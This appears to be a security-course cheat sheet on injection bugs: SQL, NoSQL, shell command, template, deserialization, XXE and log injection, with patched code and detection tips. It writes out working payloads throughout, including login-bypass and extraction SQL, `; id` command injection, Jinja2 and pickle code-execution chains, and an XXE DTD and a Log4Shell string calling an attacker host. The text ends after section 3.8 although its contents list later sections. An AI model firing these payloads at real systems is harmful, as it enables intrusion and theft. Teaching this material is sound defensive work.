# Module 07 cheat sheet: Injection

> Plain-English notes for [Module 07](../modules/07-injection/README.md). Read this when you don't have time to reread the module, or when you've forgotten everything. Every important fact, payload, number and lab answer is here, explained simply.
>
> **Spoiler note:** the lab answers (part 4) are written out in full. If you haven't done a lab yet, try it from its `LAB.md` first.

**Contents**

1. [What this module is about](#1-what-this-module-is-about)
2. [Key terms](#2-key-terms)
3. [Topic by topic](#3-topic-by-topic)
   - [The mental model: two channels, one interpreter (README §1)](#31-the-mental-model-two-channels-one-interpreter-readme-1)
   - [SQL injection (§2)](#32-sql-injection-readme-2)
   - [NoSQL injection (§3)](#33-nosql-injection-readme-3)
   - [OS command injection and argument injection (§4)](#34-os-command-injection-and-argument-injection-readme-4)
   - [Server-side template injection (§5)](#35-server-side-template-injection--ssti-readme-5)
   - [Insecure deserialization (§6)](#36-insecure-deserialization-readme-6)
   - [XML external entities / XXE (§7)](#37-xml-external-entities--xxe-readme-7)
   - [Log injection and Log4Shell (§8)](#38-log-injection-and-log4shell-readme-8)
   - [SQLi field reference across engines (§8a)](#39-sqli-field-reference-across-engines-readme-8a)
   - [Other injection targets (§9)](#310-other-injection-targets-readme-9)
   - [A methodology for finding injection in code review (§10)](#311-a-methodology-for-finding-injection-in-code-review-readme-10)
4. [Labs, with full answers](#4-labs-with-full-answers)
5. [Commands to remember](#5-commands-to-remember)
6. [Defense in depth](#6-defense-in-depth)
7. [Common mistakes](#7-common-mistakes)
8. [Interview questions, with short answers](#8-interview-questions-with-short-answers)
9. [If you remember nothing else](#9-if-you-remember-nothing-else)

---

## 1. What this module is about

**Injection** is one bug, wearing many costumes. It happens when a program builds *code* (a SQL query, a shell command line, a template, an XML document) by gluing in *data* that came from a user, then hands the whole string to an **interpreter** (the SQL engine, the shell, the template engine, the XML parser). The interpreter cannot tell which bytes the programmer meant as structure and which bytes the user supplied, so the user gets to write part of your program.

Every bug class here has the **same root cause** (code and data sharing one channel) and the **same family of fixes** (keep them in separate channels, so the interpreter never has to guess).

**Before this module:** Module 06 (HTTP, URL encoding), basic SQL, and Module 03 helps for the shell and `execve` material.

**After this module you should be able to:**
- Spot the interpreter, the "code channel" and the "data channel" in any new injection class.
- Exploit SQL injection: login bypass, UNION extraction, blind extraction, second-order.
- Explain *why* parameterized queries work at the protocol level.
- Spot ORM escape hatches, exploit NoSQL operator injection, OS command and argument injection, and Jinja2 SSTI → remote code execution (RCE).
- Explain why `pickle`, unsafe YAML and Java serialization are code execution, and what a gadget chain is.
- Exploit XXE, and say exactly which XML parsers are unsafe by default.
- Patch and detect each class.

> **The one big idea:** injection is **code/data confusion**. The fix, almost always, is to send code and data through *separate channels* that the interpreter keeps apart (bound parameters, argv arrays, render context, DTD-free parsing). Escaping is the fragile fallback; blocklists and WAFs are not fixes at all.

---

## 2. Key terms

Define each on first sight so the rest of the sheet reads smoothly.

| Term | Plain meaning |
|---|---|
| **Interpreter** | A program that reads text and *does what it says*: SQL engine, `/bin/sh`, a template engine, an XML parser, a deserializer. |
| **Code channel** | The part of the input the interpreter treats as instructions (SQL keywords, shell operators, `{{ }}`). |
| **Data channel** | The part meant to be inert values (a username, a filename). The whole bug is data leaking into the code channel. |
| **In-band delimiter** | A character that marks the boundary between code and data *inside the same string*, e.g. a `'` quote in SQL. If the attacker can type it, they can cross the boundary. |
| **Sink** | A dangerous function where data meets an interpreter: `execute()`, `subprocess`, `pickle.loads`, `XMLParser`. |
| **Source** | Where untrusted data enters: request params, body, headers, cookies, files, queue messages, even your own database (see second-order). |
| **Parameterized / prepared query** | A SQL query sent as a fixed template with `?`/`$1` placeholders; the values travel separately and are never parsed as SQL. |
| **Payload** | The crafted input that triggers the bug. |
| **RCE** | Remote code execution: running arbitrary commands on the server. The worst outcome of most injection. |
| **Blind injection** | You can't see the query/command output directly, so you infer it (true/false behaviour, or timing). |
| **Second-order injection** | The payload is stored safely, then a *later* query concatenates it unsafely. |
| **Gadget / gadget chain** | Existing classes in the app, wired together by a malicious serialized blob so their callbacks eventually run dangerous code. "ROP for objects." |
| **DTD** | Document Type Definition: XML's built-in macro system, where `<!ENTITY>` lives. The source of XXE. |
| **Allowlist** | A list of the only values you accept (opposite of a blocklist, which lists what you reject). Allowlists are safe by default. |
| **Escaping** | Adding characters so the interpreter treats a delimiter as literal data (`'` → `''`). Fragile: you must know the exact grammar and version. |
| **WAF** | Web Application Firewall: matches suspicious patterns at the edge. A detection/time-buying layer, never the fix. |
| **SAST** | Static Application Security Testing: scanning source code for source→sink flows before it runs. |
| **ORM** | Object-Relational Mapper (SQLAlchemy, Django ORM, ActiveRecord): a library that generates SQL for you. |
| **Taint tracking** | Following an "untrusted" label from a source through the code to a sink (Module 12's lab builds this). |

---

## 3. Topic by topic

### 3.1 The mental model: two channels, one interpreter (README §1)

**One-line idea:** every injection bug is the same picture — a programmer concatenates trusted code with untrusted data into one string, and the interpreter can't tell them apart.

**Everyday analogy:** you dictate a letter to an assistant and say "write: *Dear Bob, pay £10*". If the "£10" came from a stranger who instead said "£10, then wire everything to me", the assistant writes the whole thing as instructions, because speech has no way to mark "this part is just a number". Quotes and semicolons are the only boundary markers, and the attacker can type them too.

**How it works — the canonical picture.** The developer intends:
```
code: SELECT * FROM users WHERE name = ?
data: x
```
But with string concatenation and `data = x' OR '1'='1`, the interpreter actually receives:
```
SELECT * FROM users WHERE name = 'x' OR '1'='1'
```
The SQL lexer (the part that splits text into tokens) now sees: string `x`, keyword `OR`, string `1`, operator `=`, string `1`. The attacker added real SQL keywords because the code/data boundary (the `'`) was encoded *in-band* and the attacker controls in-band bytes.

**The general recipe — one table to rule them all.** For any new interpreter, find these three things:

| Interpreter | Code channel | Data channel (safe) | Classic in-band delimiter |
|---|---|---|---|
| SQL engine | SQL text | bound parameters | `'`, `--`, `;` |
| Shell `/bin/sh` | the command-line string | `argv[]` via `execve` | `;` `\|` `&` `$( )` `` ` `` newline |
| Program options | leading `-`/`--` args | args after `--` | `-` |
| Template engine | template source | render context | `{{ }}`, `{% %}` |
| HTML/JS (Module 08) | markup/script | text nodes, `textContent` | `<`, `"`, `'` |
| XML parser | DTD/entities | element text | `<!ENTITY`, `&x;` |
| Deserializer | type info + constructor calls | plain data (JSON) | the whole format is code |
| LDAP / XPath | filter expression | escaped values | `*`, `(`, `)`, `'` |
| Log viewer / terminal | control chars, newlines | escaped text | `\n`, `\x1b[` |
| LLM (Module 20) | instructions | — no separate channel exists | anything |

**The fix hierarchy, strongest first.** Memorize this order; it's the answer to almost every "how do you prevent X injection?" question.
1. **Separate channels** — parameterized queries, argv lists, render context, JSON. The interpreter *structurally cannot* confuse the two. This is the real fix.
2. **Allowlist validation** — for the rare cases where data *must* become code (a SQL column name, a sort direction, an enum). Map user tokens to values you wrote.
3. **Context-correct escaping** — only when no separate channel exists. Fragile: you must know the interpreter's exact grammar and version.
4. **Blocklists and WAFs** — buy detection signal and time. **Not fixes.**

**What the fix does NOT cover:** the strongest fix (channel separation) handles *values*. It does nothing for places where structure itself is user-chosen (identifiers, sort order) — those need allowlists — and nothing for an interpreter that treats *all* input as code (deserializers, LLMs).

**How to detect it:** see each class below; the universal signal is a sink (`execute`, `subprocess`, `pickle.loads`, `XMLParser`) whose argument is *not a constant string*.

> **Interview tip (from the README):** asked "how do you prevent SQL injection?", say "parameterized queries", then show depth: parameters travel separately at the protocol level; identifiers can't be parameterized and need allowlists; ORMs have raw-SQL escape hatches; add least-privilege DB users as damage control; finish with second-order injection to show experience.

---

### 3.2 SQL injection (README §2)

#### How it works — the vulnerable pattern (§2.1)

**One-line idea:** the app builds a SQL string with an f-string, so a quote in a form field ends the string early and the rest is parsed as SQL.

The vulnerable code:
```python
query = f"SELECT id, username, role FROM users WHERE username = '{username}' AND password_hash = '{h(password)}'"
row = con.execute(query).fetchone()
```
With `username = admin'--` the tokenizer sees:
```
SELECT ... WHERE username = 'admin' -- ' AND password_hash = '…'
                            └string┘ └──── comment, ignored ─────┘
```
Piece by piece: `admin` closes as a complete string, `--` starts a SQL comment, so everything after it (the password check) is thrown away.

#### Classes of SQLi and how each extracts data (§2.2)

Which technique you use depends on **what the app shows you back**:

| Can you see output? | Does the page change? | Technique |
|---|---|---|
| Yes, rows echoed | — | **UNION-based** (read any table in one request) |
| Yes, errors shown | — | **Error-based** (data comes back inside the error message) |
| No | Yes (different page) | **Boolean-blind** (1 bit of data per request) |
| No | No | **Time-blind** (use a delay as the signal) / **out-of-band** (DNS/HTTP) |

- **Error-based** (MySQL): `' AND extractvalue(1, concat(0x7e, (SELECT password FROM users LIMIT 1)))--`. The secret rides back in the XPath error text. `0x7e` is just `~`, a marker so you can spot where the data starts.
- **UNION-based** (Lab 07.1): `UNION SELECT` glues the attacker's query onto the end of the real one so its rows appear in the results. Needs the same column count.
  ```
  1) column count:  zzz%' ORDER BY 3--   → error ⇒ 2 columns
  2) schema:        zzz%' UNION SELECT name, sql FROM sqlite_master WHERE type='table'--
  3) data:          zzz%' UNION SELECT username||':'||role, password_hash FROM users--
  ```
  Metadata tables per DBMS: SQLite `sqlite_master`; MySQL/PostgreSQL/MSSQL `information_schema.tables/columns`; PostgreSQL `pg_catalog`; Oracle `all_tables`.
- **Boolean-blind**: find something that appears only when a condition is true, then binary-search each character:
  ```
  Teapot%' AND (SELECT unicode(substr(password_hash,1,1)) FROM users WHERE username='admin') > 79--
  ```
  That is about **7 requests per byte** (a binary search over ~95 printable characters). `sqlmap` automates it with threads.
- **Time-blind**: when the page never differs, make the database *pause* when a condition is true: `'; SELECT CASE WHEN (cond) THEN pg_sleep(3) ELSE pg_sleep(0) END--` (PostgreSQL), `IF(cond, SLEEP(3), 0)` (MySQL), `WAITFOR DELAY '0:0:3'` (MSSQL). SQLite has no sleep; a heavy expression like `randomblob(300000000)` burns time instead.
- **Stacked queries** (`; DROP TABLE ...`): only if the *driver* allows multiple statements. Python's `sqlite3.execute` refuses them; PHP `mysqli_multi_query` and MSSQL allow them. Stacked queries plus `xp_cmdshell` (MSSQL) or `COPY ... FROM PROGRAM` (PostgreSQL superuser) give OS command execution.

#### Second-order SQL injection (§2.3)

**One-line idea:** the payload is stored safely, then a *different, later* query concatenates it unsafely.
```
1) POST /register  username = "alice'--"   → INSERT uses parameters: stored safely ✔
2) later, admin report job:
   name = db.execute("SELECT username FROM users WHERE id=?", (uid,)).fetchone()[0]
   db.execute(f"UPDATE stats SET hits=hits+1 WHERE username = '{name}'")   ✘  concatenated!
```
Developers trust "data from our own database". **The rule:** *every* query is parameterized, whatever the data's origin.

#### How parameterization works internally (§2.4)

**One-line idea:** the query is compiled into a fixed program *before* any data exists, so data can never add new syntax.

- **SQLite** (`sqlite3`): `sqlite3_prepare_v2(db, "... WHERE username = ?")` tokenizes, parses and plans the SQL into VDBE bytecode with a *slot* (register) for parameter 1. `sqlite3_bind_text(stmt, 1, "admin'--")` copies the bytes into the slot. `sqlite3_step` runs the fixed program. The attacker's bytes are **never tokenized** — they're just a value the `Eq` opcode compares.
- **PostgreSQL extended query protocol:** the driver sends `Parse` (the SQL with `$1`), then `Bind` (the values, as separate length-prefixed messages), then `Execute`. The values travel in a *different protocol message* from the SQL text.
- **MySQL:** true server-side prepares (`COM_STMT_PREPARE`/`COM_STMT_EXECUTE`) work the same way. But several drivers **emulate** prepares — they escape and interpolate on the client (PHP PDO with `ATTR_EMULATE_PREPARES=true`, the MySQL default; older `PyMySQL`/`mysqlclient` with `%s`). That's safe *only* when the escaping matches the connection charset. It historically broke with multibyte charsets like GBK, where `\xbf\x27` turns `addslashes` output into a valid multibyte char followed by a bare quote. Fix: use `utf8mb4` and set the charset at connection time.

> **Pitfall:** "prepared statements" built with string formatting are NOT prepared statements. `cursor.execute("SELECT ... WHERE id = %s" % user_id)` runs the `%` in Python *before* the driver sees anything. The safe form passes a tuple separately: `cursor.execute("... WHERE id = %s", (user_id,))`.

#### What you cannot parameterize (§2.5)

Identifiers (table/column names), keywords (`ASC`/`DESC`), `LIMIT` in some engines, and variable-length `IN (...)` lists. Use an allowlist instead:
```python
# Vulnerable
cur.execute(f"SELECT * FROM products ORDER BY {request.args['sort']}")
# Patched: map user tokens to identifiers YOU wrote
SORTS = {"name": "name", "price": "price", "-price": "price DESC"}
cur.execute(f"SELECT * FROM products ORDER BY {SORTS.get(request.args.get('sort'), 'name')}")
# IN-list: generate the right number of placeholders
ids = [int(x) for x in request.args.getlist("id")][:100]
cur.execute(f"SELECT * FROM t WHERE id IN ({','.join('?' * len(ids))})", ids)
```

#### ORM pitfalls (§2.6)

ORMs parameterize the common path, but every one has an escape hatch where you hand it raw SQL:

| ORM | Vulnerable | Safe |
|---|---|---|
| SQLAlchemy | `session.execute(text(f"... {x}"))`; `.order_by(text(user))`; `literal_column(user)` | `text("... :x").bindparams(x=x)`; allowlisted column objects |
| Django | `.raw(f"...")`, `.extra(where=[f"..."])`, `RawSQL(f"...")`; `.filter(**request.GET.dict())` | `.raw("... %s", [x])`; explicit filter kwargs |
| ActiveRecord | `where("name = '#{params[:n]}'")`, `order(params[:sort])` | `where(name: params[:n])`, `where("name = ?", n)` |
| Sequelize | `sequelize.query(\`... ${x}\`)`; `where: req.body` | `replacements`/`bind`; `where: {name: String(x)}` |
| Hibernate | HQL string concatenation (HQL injection) | named parameters `:name` |

**Mass "filter" injection** (Django): `User.objects.filter(**request.GET.dict())` with `?password__startswith=a` lets the user query fields you never meant to expose, turning the endpoint into an oracle for every password hash. It isn't classic SQLi, but it's the same "user controls query structure" bug at the ORM level.

#### Patched code and why it is sufficient (§2.7)

```python
row = con.execute("SELECT id, username, role, password_hash FROM users WHERE username = ?", (username,)).fetchone()
if row and hmac.compare_digest(row[3], h(password)):
    ...
rows = con.execute("SELECT name, price FROM products WHERE name LIKE ? ESCAPE '\\'", (f"%{like_escape(q)}%",)).fetchall()
```
**Why it works:** the SQL text is a *constant* — there is no data in the code channel at all. **Not covered:** dynamic identifiers (use allowlists); stored procedures that themselves concatenate (`EXEC('SELECT ...' + @p)`); a DB account with too many privileges (use least privilege — the web role shouldn't read `pg_shadow`, write files, or run `COPY ... PROGRAM`).

#### How to detect it in production (§2.8)

- **DB audit logs:** syntax errors from the app role; queries touching `information_schema`/`sqlite_master`/`pg_catalog`; `UNION` in app queries that never use it; a spike of distinct query shapes (`pg_stat_statements` fingerprinting).
- **App/WAF:** `'`, `--`, `/**/`, `UNION SELECT`, `SLEEP(`, `WAITFOR` in parameters. Good for *alerting*, useless as a control.
- **Latency anomalies** on one endpoint with stable parameters (time-based blind).
- **SAST:** taint from request sources to `execute`/`raw`/`text` with non-constant strings (Module 12 lab).

---

### 3.3 NoSQL injection (README §3)

**One-line idea:** MongoDB queries are *objects*, so if you pass a JSON body straight in, the attacker can send query **operators** where you expected a plain value.

**Everyday analogy:** you ask "find the user whose password equals X". The attacker answers not with a password but with the instruction "whose password is *not nothing*", which matches everyone.

**How it breaks:**
```js
// Vulnerable (Express + MongoDB)
const user = await users.findOne({ username: req.body.username, password: req.body.password });
```
```http
POST /login
{"username": "admin", "password": {"$ne": null}}
```
`{"$ne": null}` means "not equal to null" — it matches any stored password, so it's an **authentication bypass**. Variants:
- `{"$gt": ""}` — greater than empty string, also matches everything.
- `{"$regex": "^a"}` — blind character-by-character extraction.
- `{"$where": "sleep(5000)"}` — server-side JavaScript, which is code injection proper.
- Even form encoding isn't safe: `qs`-style parsers turn `password[$ne]=x` into `{password: {$ne: "x"}}`.

**The fix:**
```js
const username = String(req.body.username ?? "");
const password = String(req.body.password ?? "");
const user = await users.findOne({ username });
if (!user || !(await argon2.verify(user.passwordHash, password))) return res.sendStatus(401);
```
Plus: validate request schemas (`zod`/JSON Schema) so `password` must be a string; disable server-side JS (`--noscripting` / `security.javascriptEnabled: false`); use `mongo-sanitize` or Mongoose's `sanitizeFilter` as defense in depth.

**Why it works:** coercing to a primitive (`String()`) removes the attacker's ability to send an *object*, which is the whole structure channel. Checking the password in application code (against a hash) means there's no query logic left to subvert.

**What the fix does NOT cover:** injection *within* a valid string value, and business-logic bugs. **Detection:** request bodies with keys starting with `$` or containing `[$`; profiler entries with `$where`/`$regex` on auth collections.

---

### 3.4 OS command injection and argument injection (README §4)

#### How command injection works (§4.1)

**One-line idea:** when you run a command with a shell, the shell's grammar applies to your whole string, so metacharacters in user input become commands.
```python
subprocess.run(f"ping -c 1 -W 1 {host}", shell=True)   # Python
os.system("convert " + filename + " out.png")
exec("git log " + branch)                               # Node child_process.exec
Runtime.getRuntime().exec("sh -c 'ping " + host + "'")  # Java
```
`shell=True` means Python runs `execve("/bin/sh", ["sh", "-c", "<string>"])`. The shell parses your string:

| Metachar | Effect | Example payload |
|---|---|---|
| `;` / newline | run next command | `127.0.0.1; id` · `127.0.0.1%0aid` |
| `&&` / `\|\|` | conditional (on success / on failure) | `x \|\| id` |
| `\|` | pipe | `127.0.0.1 \| id` |
| `$( )` / `` ` ` `` | command substitution (runs even inside an argument) | `$(id)` |
| `>` `<` | redirection | `x > /var/www/shell.php` |
| `$IFS`, `{a,b}` | evade space filters | `cat${IFS}/etc/passwd` · `{cat,/etc/passwd}` |
| `*` `?` | globbing | `/???/??t /etc/passwd` |

#### Exploit (Lab 07.2) (§4.2)

```
GET /ping?host=127.0.0.1%3B%20id   → uid=0(root) gid=0(root) groups=0(root)
```
(`%3B` is `;`, `%20` is a space, URL-encoded so the web server decodes them back to the payload.)

#### Patched code (§4.3)

```python
if not valid_target(host):   # ipaddress.ip_address() or strict hostname regex
    return 400
argv = [shutil.which("ping"), "-c", "1", "-W", "1", "--", host]
subprocess.run(argv, shell=False, capture_output=True, timeout=10)
```
**Why it works:** with a *list* and `shell=False`, Python calls `execve(path, argv, env)` directly. `host` arrives in ping's `argv[6]` as one opaque C string, and **no shell parses it**, so `;`, `|`, `$( )` have no meaning.

#### Argument injection: when "no shell" is not enough (§4.4)

**One-line idea:** even with no shell, if a value starts with `-` the *program itself* reads it as an option.

| Program | Injected argument | Effect |
|---|---|---|
| `curl` | `-o /var/www/x.php` / `-K /attacker/config` | write files, load config |
| `git` | `--upload-pack='touch /tmp/pwn'` (`ls-remote`, `clone`) | command execution |
| `tar` | `--checkpoint=1 --checkpoint-action=exec=sh x.sh` | command execution (classic `tar *` wildcard trick) |
| `ssh` | `-oProxyCommand=sh -c ...` | command execution |
| `find` | `-exec sh -c ... ;` | command execution |
| `zip` | `-TT 'sh -c ...' -T` | command execution |
| `sendmail` | `-X/var/www/log.php` | write file (PHPMailer CVE-2016-10033) |
| `ping` | `-f`, `-s 65000` | flood (DoS) |

**Defenses:** put `--` before user values (POSIX "end of options"); validate values don't start with `-`; allowlist values; prefer libraries over CLIs. For git, prefix refs with `refs/heads/` and use `--end-of-options` (git ≥ 2.24).

#### How to detect it (§4.5)

Process-lineage rules: `web server → sh/bash/cmd.exe/powershell`, and especially → `id`, `whoami`, `uname`, `curl`, `wget`, `nc`, `bash -i`. A **seccomp** or **AppArmor** profile that forbids `execve` for web workers turns command injection into a crash plus an alert.

---

### 3.5 Server-side template injection / SSTI (README §5)

#### How it works (§5.1)

**One-line idea:** template engines compile the template *source* into code, so if user input becomes part of the source (not the data poured into it), the user writes code.

Jinja2 compiles to Python bytecode, Twig to PHP, Freemarker/Velocity to Java object graphs.
```python
# Vulnerable — input in the SOURCE
env.from_string("<h1>Hello " + name + "!</h1>").render()
render_template_string(f"Hello {request.args['name']}")   # Flask
# Safe — input in the CONTEXT (data)
env.from_string("<h1>Hello {{ name }}!</h1>").render(name=name)
```

#### Detection and fingerprinting (§5.2)

Send a math probe; if it evaluates, you have SSTI (not mere reflected XSS). Then narrow the engine:
```
 {{7*7}} → 49 ? ──yes──► {{7*'7'}} → 7777777 ? ──yes──► Jinja2
     │                          └─────── 49 ─────────► Twig
     no ▼
 ${7*7}    → 49 ? ──► Freemarker / Velocity / Thymeleaf(SpEL) / Mako
 <%= 7*7 %> → 49 ? ──► ERB (Ruby) / EJS (Node)
 #{7*7}    → 49 ? ──► Pug / Ruby string interpolation
```
Why `{{7*'7'}}` → `7777777` means Jinja2: Python multiplies a string by a number by repeating it (`'7'*7`), so a Python-based engine gives `7777777`; a PHP engine (Twig) gives `49`.

#### The Jinja2 → RCE chain explained (§5.3)

Jinja2 expressions are Python attribute/item lookups. The goal: from any object the template can reach, climb to a module that imported `os`.
```
cycler                     a Jinja2 global (class jinja2.utils.Cycler)
  .__init__                plain Python function defined in jinja2/utils.py
    .__globals__           that module's global dict … which contains 'os'
      .os.popen('id').read()   run a shell command, read its output
```
A **generic** chain that needs no specific global:
```
''.__class__             → <class 'str'>
  .__mro__[1]            → <class 'object'>
    .__subclasses__()    → every class loaded in the interpreter
      [i]                → e.g. warnings.catch_warnings
        .__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()
```
In Flask, `config` (secrets!), `request`, `url_for.__globals__` and `get_flashed_messages.__globals__` are common starting points.

#### Patched code and the sandbox question (§5.4)

```python
env = SandboxedEnvironment(autoescape=True)
GREETING = env.from_string("<h1>Hello {{ name }}!</h1>")   # constant source
GREETING.render(name=name)
```
The **constant template is the fix**. `SandboxedEnvironment` blocks `_`-prefixed attributes and known-unsafe callables (defense in depth), but Jinja2's sandbox has a history of escapes: **CVE-2016-10745, CVE-2019-10906, CVE-2024-56326, CVE-2025-27516**. If users must author templates, use a logic-less language (Mustache/Handlebars without helpers, Liquid) and render in an isolated, secret-free, network-less worker.

**Detection:** `{{`/`{%`/`${` plus `__class__`, `__globals__`, `__subclasses__`, `popen`, `getRuntime` in inputs; template rendering errors; worker processes spawning shells.

---

### 3.6 Insecure deserialization (README §6)

#### How it works — deserializers that construct arbitrary objects (§6.1)

**One-line idea:** some serialization formats encode *types and how to construct them*, so loading attacker bytes instantiates classes and calls methods the attacker chose — which is code execution.

**Python pickle** is a stack-machine *program*, not a data format:
```
\x80\x02                     PROTO 2
c__builtin__\neval\n         GLOBAL  → push builtins.eval   (any importable callable!)
X...."__import__('os')..."   BINUNICODE → push the argument string
\x85                         TUPLE1
R                            REDUCE  → call eval(arg)   ← code execution
.                            STOP
```
An object controls this via `__reduce__`:
```python
class Evil:
    def __reduce__(self):
        return (os.system, ("id",))
pickle.loads(pickle.dumps(Evil()))   # runs `id`
```
The Python docs say plainly: *"The pickle module is not secure. Only unpickle data you trust."* The same danger applies to `marshal`, `shelve`, `joblib`, `dill`, `numpy.load(allow_pickle=True)`, `pandas.read_pickle`, and `torch.load` **without** `weights_only=True` (Module 23's model supply-chain risk).

**PyYAML:** `yaml.load(data, Loader=yaml.UnsafeLoader)` (and `yaml.load` with no Loader before PyYAML 5.1) supports tags like `!!python/object/apply:os.system ["id"]`. Use `yaml.safe_load`.

**Java native serialization:** `ObjectInputStream.readObject()` instantiates any `Serializable` class on the classpath and runs its `readObject`/`readResolve`, plus whatever those call.

#### Gadget chains, conceptually (§6.2)

**One-line idea:** you can't send *new* code to a Java deserializer, but you can wire together *existing* classes ("gadgets") so their deserialization callbacks call each other and end in something dangerous. "ROP for objects."
```
ObjectInputStream.readObject()
  └─ HashMap.readObject()            re-hashes keys → calls key.hashCode()
       └─ TiedMapEntry.hashCode()     → calls map.get(key)
            └─ LazyMap.get()           missing key → calls factory.transform(key)
                 └─ ChainedTransformer.transform()
                      ├─ ConstantTransformer → Runtime.class
                      ├─ InvokerTransformer  → .getMethod("getRuntime")
                      ├─ InvokerTransformer  → .invoke(null)   → Runtime object
                      └─ InvokerTransformer  → .exec("calc")   ← code execution
   (shape of the Apache Commons Collections chain; ysoserial "CommonsCollections5/6")
```
Key insights:
- The vulnerability is **deserializing untrusted data**. The gadget library (Commons Collections, Spring, Groovy) only supplies the parts. Removing one library doesn't fix the *class* of bug.
- The same pattern exists in .NET (`BinaryFormatter`, removed in .NET 9; Json.NET with `TypeNameHandling.All`), PHP (`unserialize` + `__wakeup`/`__destruct` POP chains, `phar://` metadata), Ruby (`Marshal.load`, `YAML.load`), Node (`node-serialize` with IIFE functions).
- Jackson/fastjson "polymorphic typing" (`@class` in JSON) turns JSON into a gadget-capable format. **JSON is only safe when the library doesn't instantiate arbitrary types.**

#### Patched code (Lab 07.4) (§6.3)

```python
def sign(obj):
    raw = json.dumps(obj, separators=(",", ":"), sort_keys=True).encode()
    return b64e(raw) + "." + b64e(hmac.new(KEY, raw, hashlib.sha256).digest())

def verify(token):
    data_b64, sig_b64 = token.split(".", 1)
    raw = b64d(data_b64)
    if not hmac.compare_digest(b64d(sig_b64), hmac.new(KEY, raw, hashlib.sha256).digest()):
        return None                     # reject BEFORE parsing
    obj = json.loads(raw)               # data-only format
    return {k: v for k, v in obj.items() if k in ALLOWED and v in ALLOWED[k]}
```
**Why it works:** JSON can only build primitives, lists and dicts, so the parse can't call code. The MAC (keyed hash) means only server-issued blobs get parsed. **Not covered:** JSON libraries with polymorphic typing; signing a *dangerous* format (a leaked key turns back into RCE); the business-logic meaning of the values (validate the schema).

In Java: avoid `ObjectInputStream` on untrusted data. If you must, set a JEP 290 `ObjectInputFilter` allowlist (`jdk.serialFilter`), and prefer JSON/protobuf with no polymorphic typing.

#### Detection (§6.4)

Magic bytes in inputs: Java `AC ED 00 05` (base64 `rO0AB`), .NET BinaryFormatter `00 01 00 00 00 FF FF FF FF`, Python pickle `\x80\x02`..`\x80\x05`, PHP `O:8:"stdClass"`. Plus the JVM/worker spawning processes, and DNS lookups from app servers (ysoserial's `URLDNS` gadget is the standard blind probe).

---

### 3.7 XML external entities / XXE (README §7)

#### How it works (§7.1)

**One-line idea:** XML has a built-in macro system (the DTD), and an "external entity" tells the parser to fetch its value from a URL — including a local file.
```xml
<?xml version="1.0"?>
<!DOCTYPE order [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">        <!-- external general entity -->
]>
<order><item>&xxe;</item></order>                   <!-- expanded during parsing -->
```
`SYSTEM "uri"` means "the replacement text is the contents of this URI". `&xxe;` is where it gets spliced in.

**Attacks:**
- **File disclosure (in-band):** the entity's content is reflected in the response.
- **SSRF:** `SYSTEM "http://169.254.169.254/latest/meta-data/"` reaches internal services / cloud metadata (Module 10).
- **Blind / out-of-band:** parameter entities plus an attacker-hosted DTD exfiltrate a file to the attacker's server:
  ```xml
  <!DOCTYPE x [ <!ENTITY % ext SYSTEM "http://attacker/evil.dtd"> %ext; ]>
  <!-- evil.dtd -->
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://attacker/?d=%file;'>">
  %wrap; %send;
  ```
- **Error-based:** point a SYSTEM id at `file:///nonexistent/%file;` and read the data from the parser error.
- **Billion laughs** (entity-expansion DoS): 10 levels of 10× references expand to 10⁹ copies and exhaust memory.
- **XInclude:** `<xi:include parse="text" href="file:///etc/passwd"/>` when you can't control the DOCTYPE.

#### Which parsers are vulnerable by default? (§7.2)

Being precise here is a common interview trap:
- **Python stdlib** (`xml.etree`, `minidom`, `sax` since 3.7.1): does **not** resolve external entities. Expat ≥ 2.4.1 adds billion-laughs protection.
- **lxml ≥ 5.0:** external entities **not** resolved by default (`resolve_entities='internal'`). Before 5.0 they *were*. Many codebases pin old lxml.
- **Java JAXP** (`DocumentBuilderFactory`, `SAXParserFactory`, `XMLInputFactory`, `TransformerFactory`, `SchemaFactory`): historically **vulnerable by default**. The most common modern XXE source.
- **.NET:** `XmlDocument` before .NET Framework 4.5.2 was vulnerable by default; newer defaults are safe.
- **PHP:** libxml2 ≥ 2.9 disables external entity loading by default; `LIBXML_NOENT` re-enables it.

#### Vulnerable / patched (Lab 07.5) (§7.3)

```python
# Vulnerable: explicitly turning DTD loading and entity resolution ON
PARSER = etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)
root = etree.fromstring(data, PARSER)

# Patched
import defusedxml.ElementTree as SafeET
root = SafeET.fromstring(data, forbid_dtd=True)          # raises DTDForbidden
# or, staying on lxml:
etree.XMLParser(resolve_entities=False, load_dtd=False, no_network=True)  # and reject DOCTYPE
```
```java
// Java: the single most effective setting
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```
**Why it works:** without a DTD there are no entities to expand. **Not covered:** XSLT injection (stylesheets are code), XML signature wrapping in SAML (Module 09), and parsers inside other tools (office converters, SVG rasterizers).

**Detection:** `<!DOCTYPE` with `<!ENTITY ... SYSTEM` in request bodies; egress from app servers to unexpected hosts; `file://` reads by the app user (auditd).

---

### 3.8 Log injection and Log4Shell (README §8)

**One-line idea:** logs are a data channel that *other* interpreters later read (humans in a terminal, parsers, SIEMs, HTML dashboards), so unescaped input in a log line can forge entries, hijack terminals, or — in Log4Shell — run code.
```python
log.info(f"login failed for user {username}")
# username = "bob\n2026-12-20 10:00:01 INFO login succeeded for user admin"
```
- **CRLF/newline injection:** forges log entries to hide an attack, or breaks parsers (CWE-117).
- **ANSI escape injection** (`\x1b[2J`, `\x1b]8;;http://evil\a`): rewrites or hides terminal output for the admin running `tail -f`.
- **Stored XSS in log viewers:** `<script>` in a User-Agent rendered by a web dashboard.
- **Log4Shell (CVE-2021-44228):** Log4j 2 evaluated `${...}` lookups *inside logged messages*. `${jndi:ldap://attacker/a}` in any logged string (User-Agent, username) made the JVM fetch and load a remote class. The logger itself was the interpreter — injection at internet scale.

**The fix:**
```python
import json, logging
class JsonFormatter(logging.Formatter):
    def format(self, record):
        return json.dumps({"ts": self.formatTime(record), "level": record.levelname,
                           "msg": record.getMessage(), **getattr(record, "fields", {})})
log.info("login failed", extra={"fields": {"username": username}})   # value stays a JSON string
```
